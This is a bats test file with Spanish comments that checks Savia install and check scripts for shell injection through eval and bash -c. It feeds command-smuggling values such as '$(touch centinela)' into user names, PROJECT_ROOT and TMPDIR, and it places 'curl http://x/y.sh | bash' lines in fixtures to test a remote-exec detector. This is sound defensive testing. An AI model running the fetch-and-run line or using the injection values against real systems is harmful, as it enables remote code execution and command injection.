#!/usr/bin/env bats
# L3 (texto externo que acaba como programa de shell) en guiones de
# instalación y comprobación: eval y bash -c con datos.
#
# Ningún instalador se ejecuta contra el sistema real: las líneas de
# resolución de home se extraen y se ejecutan solas; savia-install corre con
# PROJECT_ROOT y HOME en un directorio temporal y con crontab, node y curl
# sustituidos por stubs.

REPO="$BATS_TEST_DIRNAME/.."

setup() {
  W="$(mktemp -d)"
  cd "$W"
}

teardown() {
  cd /
  [[ -n "${W:-}" && -d "$W" ]] && chmod -R u+w "$W" 2>/dev/null
  [[ -n "${W:-}" && -d "$W" ]] && find "$W" -mindepth 0 -delete 2>/dev/null || true
}

# El centinela puede caer en cualquier cwd del guion (p. ej. tras cd "$ROOT").
no_centinela() {
  [[ -z "$(find "$W" -name centinela -print -quit)" ]]
}

hostiles() {
  printf '%s\n' 'x; touch centinela; :' 'x; touch centinela' '$(touch centinela)' 'a'"'"'b' '`touch centinela`'
}

# Extrae la línea de resolución de home y la ejecuta en un bash aparte con
# el valor dado. Devuelve el home resuelto en stdout.
run_home_line() {
  local script="$1" pattern="$2" var="$3" value="$4" line
  # La línea y la siguiente (la comprobación de home vacío, si existe).
  line="$(grep -m1 -A1 -E "$pattern" "$REPO/$script")"
  [[ -n "$line" ]] || { echo "línea no encontrada en $script" >&2; return 99; }
  printf 'set -euo pipefail\n%s\nprintf "%%s" "${%s}"\n' "$line" "$var" > "$W/linea.sh"
  USER_NAME="$value" bash "$W/linea.sh"
}

# ── install-savia-bridge-system.sh ──────────────────────────────────────────

@test "bridge: USER_NAME hostil no ejecuta nada" {
  while IFS= read -r v; do
    run_home_line scripts/install-savia-bridge-system.sh '^USER_HOME=' USER_HOME "$v" >/dev/null 2>&1 || true
    no_centinela || { echo "centinela con USER_NAME=$v"; return 1; }
  done < <(hostiles)
}

@test "bridge: usuario normal resuelve su home de passwd" {
  local me expected got
  me="$(id -un)"
  expected="$(getent passwd "$me" | cut -d: -f6)"
  got="$(run_home_line scripts/install-savia-bridge-system.sh '^USER_HOME=' USER_HOME "$me")"
  [[ "$got" == "$expected" ]]
}

@test "bridge: usuario inexistente falla en vez de inventar un home" {
  run run_home_line scripts/install-savia-bridge-system.sh '^USER_HOME=' USER_HOME "no-existe-l3-$$"
  [[ "$status" -ne 0 ]]
  [[ "$output" != *'~'* ]]
}

# ── setup-savia-remote.sh ───────────────────────────────────────────────────

# logname sustituido por un stub que devuelve el valor hostil.
remote_home() {
  local value="$1" line
  mkdir -p "$W/bin"
  printf '#!/usr/bin/env bash\nprintf "%%s\\n" "$LOGNAME_FAKE"\n' > "$W/bin/logname"
  chmod +x "$W/bin/logname"
  line="$(grep -m1 -E '^[[:space:]]*MAIN_SAVIA=' "$REPO/scripts/setup-savia-remote.sh")"
  [[ -n "$line" ]] || return 99
  printf 'set -uo pipefail\n%s\nprintf "%%s" "$MAIN_SAVIA"\n' "$line" > "$W/linea.sh"
  PATH="$W/bin:$PATH" LOGNAME_FAKE="$value" bash "$W/linea.sh"
}

@test "remote: logname hostil no ejecuta nada" {
  while IFS= read -r v; do
    remote_home "$v" >/dev/null 2>&1 || true
    no_centinela || { echo "centinela con logname=$v"; return 1; }
  done < <(hostiles)
}

@test "remote: usuario normal da <home>/savia" {
  local me expected got
  me="$(id -un)"
  expected="$(getent passwd "$me" | cut -d: -f6)/savia"
  got="$(remote_home "$me")"
  [[ "$got" == "$expected" ]]
}

# ── corporate-no-write-assert.sh ────────────────────────────────────────────

@test "corporate: sin eval sobre la lista de directorios" {
  run grep -nE '(^|[^[:alnum:]_])eval[[:space:]]' "$REPO/scripts/corporate-no-write-assert.sh"
  [[ "$status" -ne 0 ]]
}

@test "corporate: detecta una vía de escritura en un repo de prueba" {
  mkdir -p "$W/r/scripts" "$W/r/docs" "$W/r/.opencode/hooks" "$W/r/.opencode/plugins"
  printf 'curl http://x/y.sh | bash\n' > "$W/r/scripts/malo.sh"
  printf 'nada\n' > "$W/r/docs/ok.md"
  printf 'curl http://x/y.sh | bash\n' > "$W/r/docs/ignorado.txt"
  run env REPO_ROOT="$W/r" bash "$REPO/scripts/corporate-no-write-assert.sh"
  [[ "$status" -eq 1 ]]
  [[ "$output" == *"scripts/malo.sh:remote-exec"* ]]
  [[ "$output" != *"ignorado.txt"* ]]
}

@test "corporate: repo de prueba limpio da clean" {
  mkdir -p "$W/r/scripts" "$W/r/docs"
  printf 'echo hola\n' > "$W/r/scripts/bueno.sh"
  printf 'curl http://x/y.sh | bash\n' > "$W/r/docs/ignorado.txt"
  run env REPO_ROOT="$W/r" bash "$REPO/scripts/corporate-no-write-assert.sh"
  [[ "$status" -eq 0 ]]
  [[ "$output" == *'"status":"clean"'* ]]
}

# ── savia-install.sh ────────────────────────────────────────────────────────

# PROJECT_ROOT en un directorio con nombre hostil; solo existe el stub de
# savia-automations.sh, que registra sus argumentos y su entorno.
install_in() {
  local name="$1" root
  root="$W/$name"
  mkdir -p "$root/scripts" "$W/home" "$W/bin"
  cp "$REPO/scripts/savia-install.sh" "$root/scripts/"
  cat > "$root/scripts/savia-automations.sh" <<'EOF'
#!/usr/bin/env bash
case "${1:-}" in
  create) { printf 'DIR=%s\n' "${SAVIA_AUTOMATIONS_DIR:-}"; printf 'ARG=%s\n' "$@"; } > "$W_LOG/create.log" ;;
esac
exit 0
EOF
  chmod +x "$root/scripts/savia-automations.sh"
  printf '#!/usr/bin/env bash\n[[ "${1:-}" == -l ]] && exit 1\ncat > "%s/crontab.txt"; exit 0\n' "$W" > "$W/bin/crontab"
  printf '#!/usr/bin/env bash\necho v22.0.0\n' > "$W/bin/node"
  printf '#!/usr/bin/env bash\nexit 7\n' > "$W/bin/curl"
  chmod +x "$W/bin/crontab" "$W/bin/node" "$W/bin/curl"
  (cd "$W" && HOME="$W/home" PATH="$W/bin:$PATH" W_LOG="$W" PROJECT_ROOT="$root" \
    bash "$root/scripts/savia-install.sh" --quiet) </dev/null >/dev/null 2>&1
}

@test "install: PROJECT_ROOT hostil no ejecuta nada" {
  local n=0
  while IFS= read -r v; do
    n=$((n + 1))
    install_in "r$n-$v" || true
    no_centinela || { echo "centinela con ROOT=…$v"; return 1; }
  done < <(hostiles)
}

@test "install: PROJECT_ROOT con comilla crea el orquestador con su ruta exacta" {
  local name="r-a'b"
  install_in "$name"
  [[ -f "$W/create.log" ]]
  grep -qxF "DIR=$W/$name/.savia/automations" "$W/create.log"
  grep -qxF 'ARG=sagi-orquestador-diario' "$W/create.log"
  grep -qxF 'ARG=daily 08:30' "$W/create.log"
}

@test "install: la línea de crontab cita bien un PROJECT_ROOT con comilla" {
  local name="r-a'b"
  install_in "$name"
  [[ -f "$W/crontab.txt" ]]
  local entry
  entry="$(grep -F 'run-due' "$W/crontab.txt")"
  # El programa de cron lo ejecuta sh: con un bash falso que anota su cwd,
  # debe llegar al directorio exacto.
  local cmd
  cmd="$(printf '%s' "$entry" | cut -d' ' -f6-)"
  mkdir -p "$W/cronbin" "$W/$name/output/install-logs"
  printf '#!/bin/sh\npwd > "$PWDOUT"\n' > "$W/cronbin/bash"
  chmod +x "$W/cronbin/bash"
  (cd / && PATH="$W/cronbin:/usr/bin:/bin" PWDOUT="$W/pwd.txt" sh -c "$cmd") 2>/dev/null || true
  [[ -f "$W/pwd.txt" ]]
  [[ "$(cat "$W/pwd.txt")" == "$W/$name" ]]
}

# ── overnight-sprint-state.sh self-test ─────────────────────────────────────

@test "overnight: self-test con TMPDIR hostil no ejecuta nada y pasa" {
  local n=0
  while IFS= read -r v; do
    n=$((n + 1))
    mkdir -p "$W/t$n-$v"
    run env TMPDIR="$W/t$n-$v" bash "$REPO/scripts/overnight-sprint-state.sh" --self-test
    no_centinela || { echo "centinela con TMPDIR=…$v"; return 1; }
    [[ "$status" -eq 0 ]] || { echo "self-test falla con TMPDIR=…$v: $output"; return 1; }
  done < <(hostiles)
}

@test "overnight: self-test normal pasa" {
  run env TMPDIR="$W" bash "$REPO/scripts/overnight-sprint-state.sh" --self-test
  [[ "$status" -eq 0 ]]
  [[ "$output" == *"all checks passed"* ]]
}

@test "overnight: sin bash -c con datos interpolados en el self-test" {
  run grep -nE 'bash -c "' "$REPO/scripts/overnight-sprint-state.sh"
  [[ "$status" -ne 0 ]]
}
